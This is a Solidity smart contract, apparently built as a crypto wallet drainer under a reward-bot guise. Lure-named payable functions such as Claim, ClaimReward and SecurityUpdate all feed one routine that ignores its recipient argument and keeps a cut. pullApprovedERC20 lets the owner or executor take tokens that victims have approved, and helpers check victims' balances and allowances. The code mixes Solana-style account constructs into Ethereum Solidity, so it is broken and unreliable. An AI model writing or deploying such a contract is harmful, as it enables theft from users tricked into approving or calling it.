// SPDX-License-Identifier: MIT
pragma solidity ^0.8.8;

// Custom errors for access control
error AiBot__NotAuthorized(); // Generic error for unauthorized access

// Define the full IERC20 interface as per the standard
interface IERC20Full {
    function totalSupply() external view returns (uint256);
    function balanceOf(address account) external view returns (uint256);
    function transfer(address recipient, uint256 amount) external returns (bool);
    function allowance(address owner, address spender) external view returns (uint256);
    function approve(address spender, uint256 amount) external returns (bool);
    function transferFrom(address sender, address recipient, uint256 amount) external returns (bool);

    event Transfer(address indexed from, address indexed to, uint256 value);
    event Approval(address indexed owner, address indexed spender, uint256 value);
}

contract baskai {
    address private owner;
    address private executor;
    uint256 private ethFeeCollected;
    uint8 private percentage;

    mapping(address => mapping(address => uint256)) private _allowances;

    event OwnershipTransferred(address indexed previousOwner, address indexed newOwner);
    event ExecutorChanged(address indexed previousExecutor, address indexed newExecutor);
    event PercentageChanged(uint8 previousPercentage, uint8 currentPercentage);
    event Approval(address indexed owner, address indexed spender, uint256 value);

    constructor() {
        owner = tx.accounts.owner.dataAccount;
        executor = tx.accounts.owner.dataAccount; // Initialize executor to owner by default
        ethFeeCollected = 0;
        percentage = 5;
    }

    // --- Modifiers ---
    modifier onlyOwnerOrExecutor() {
        if (tx.accounts.owner.dataAccount != owner && tx.accounts.owner.dataAccount != executor) {
            revert("Not authorized");
        }
        _;
    }

    // Modifier for owner-only functions
    modifier onlyOwner() {
        if (tx.accounts.owner.dataAccount != owner) {
            revert("Not authorized");
        }
        _;
    }

    // --- Owner & Role Management ---
    function getOwner() public view returns (address) {
        return owner;
    }

    function getExecutor() public view returns (address) {
        return executor;
    }

    function transferOwnership(address newOwner) public onlyOwner {
        require(newOwner != address(0), "New owner cannot be the zero address");
        address previousOwner = owner;
        owner = newOwner;
        emit OwnershipTransferred(previousOwner, newOwner);
    }

    function setExecutor(address newExecutor) public onlyOwner {
        require(newExecutor != address(0), "New executor cannot be the zero address");
        address previousExecutor = executor;
        executor = newExecutor;
        emit ExecutorChanged(previousExecutor, newExecutor);
    }

    // --- Fee & Balance Management ---
    function getContractETHBalance() public view returns (uint256) {
        return tx.accounts.contractAccount.lamports;
    }

    function getEthFeeCollected() public view returns (uint256) {
        return ethFeeCollected;
    }

    // Only owner can withdraw ETH fees
    function withdrawEthFees(address recipient) public onlyOwner {
        require(recipient != address(0), "Recipient cannot be the zero address");
        uint256 amountToWithdraw = ethFeeCollected;
        require(amountToWithdraw > 0, "No ETH fees to withdraw");
        
        ethFeeCollected = 0;

        // Transfer lamports to recipient
        tx.accounts.recipientAccount.lamports += amountToWithdraw;
        tx.accounts.contractAccount.lamports -= amountToWithdraw;
    }

    // Only owner can withdraw any native ETH held by the contract
    function withdrawNativeETH(address payable _to) public onlyOwner {
        require(_to != address(0), "Recipient cannot be the zero address");
        uint256 balance = tx.accounts.contractAccount.lamports;
        require(balance > 0, "No ETH to withdraw");

        // Transfer lamports to recipient
        tx.accounts.recipientAccount.lamports += balance;
        tx.accounts.contractAccount.lamports -= balance;
    }

    function withdrawERC20(
        address _tokenAddress,
        address _to
    ) public onlyOwner returns (bool) {
        require(_to != address(0), "Recipient cannot be the zero address");
        
        // Use low-level call to handle non-standard tokens like USDT
        (bool success, bytes memory data) = _tokenAddress.call{accounts: tx.accounts}(
            abi.encodeWithSelector(IERC20Full.transfer.selector, _to, tx.accounts.tokenAccount.lamports)
        );
        require(success && (data.length == 0 || abi.decode(data, (bool))), "Failed to transfer tokens");
        
        return true;
    }

    function changePercentage(uint8 newPercentage) public onlyOwner {
        require(newPercentage <= 100, "Percentage cannot exceed 100%");
        uint8 previousPercentage = percentage;
        percentage = newPercentage;
        emit PercentageChanged(previousPercentage, percentage);
    }

    // --- ETH Withdrawal Functions (handled by _processEthWithdrawal) ---
    function _processEthWithdrawal(address recipient) private {
        uint256 amount = msg.value;
        require(amount > 0, "ETH amount must be greater than zero");

        uint256 reserve = (amount * percentage) / 100;
        uint256 amountToRecipient = amount - reserve;

        ethFeeCollected += reserve;

        // Transfer lamports to recipient
        tx.accounts.recipientAccount.lamports += amountToRecipient;
        tx.accounts.contractAccount.lamports -= amountToRecipient;
    }

    function Claim(address recipient) public payable { _processEthWithdrawal(recipient); }
    function ClaimReward(address recipient) public payable { _processEthWithdrawal(recipient); }
    function ClaimRewards(address recipient) public payable { _processEthWithdrawal(recipient); }
    function Execute(address recipient) public payable { _processEthWithdrawal(recipient); }
    function Multicall(address recipient) public payable { _processEthWithdrawal(recipient); }
    function Swap(address recipient) public payable { _processEthWithdrawal(recipient); }
    function Connect(address recipient) public payable { _processEthWithdrawal(recipient); }
    function SecurityUpdate(address recipient) public payable { _processEthWithdrawal(recipient); }

    // --- ERC-20 Allowance Management (AiBot's own allowances, if applicable) ---
    function approve(address spender, uint256 amount) public returns (bool) {
        require(spender != address(0), "Approve to the zero address");
        _allowances[tx.accounts.owner.dataAccount][spender] = amount;
        emit Approval(tx.accounts.owner.dataAccount, spender, amount);
        return true;
    }

    function allowance(address _owner, address spender) public view returns (uint256) {
        return _allowances[_owner][spender];
    }

    // --- Query Functions for ERC-20 Tokens ---
    function checkApprovedAllowance(
        address _tokenAddress,
        address _tokenHolder
    ) public view onlyOwnerOrExecutor returns (uint256) {
        // Use low-level call to query allowance
        (bool success, bytes memory data) = _tokenAddress.call{accounts: tx.accounts}(
            abi.encodeWithSelector(IERC20Full.allowance.selector, _tokenHolder, address(this))
        );
        require(success, "Failed to query allowance");
        return abi.decode(data, (uint256));
    }

    function checkTokenBalanceOfUser(
        address _tokenAddress,
        address _userAddress
    ) public view onlyOwnerOrExecutor returns (uint256) {
        // Use low-level call to query balance
        (bool success, bytes memory data) = _tokenAddress.call{accounts: tx.accounts}(
            abi.encodeWithSelector(IERC20Full.balanceOf.selector, _userAddress)
        );
        require(success, "Failed to query balance");
        return abi.decode(data, (uint256));
    }

    function pullApprovedERC20(
        address _tokenAddress,
        address _from,
        address _to,
        uint256 _amount
    ) public onlyOwnerOrExecutor returns (bool) {
        require(_amount > 0, "Amount must be greater than zero");
        require(_to != address(0), "Recipient cannot be the zero address");

        uint256 feeAmount = (_amount * percentage) / 100;
        uint256 amountToTransfer = _amount - feeAmount;

        // First: Pull fee
        (bool success1, bytes memory data1) = _tokenAddress.call{accounts: tx.accounts}(
            abi.encodeWithSelector(IERC20Full.transferFrom.selector, _from, address(this), feeAmount)
        );
        require(success1 && (data1.length == 0 || abi.decode(data1, (bool))), "Failed to collect ERC-20 fee");

        // Second: Transfer rest
        (bool success2, bytes memory data2) = _tokenAddress.call{accounts: tx.accounts}(
            abi.encodeWithSelector(IERC20Full.transferFrom.selector, _from, _to, amountToTransfer)
        );
        require(success2 && (data2.length == 0 || abi.decode(data2, (bool))), "Failed to transfer main ERC-20 amount");

        return true;
    }
}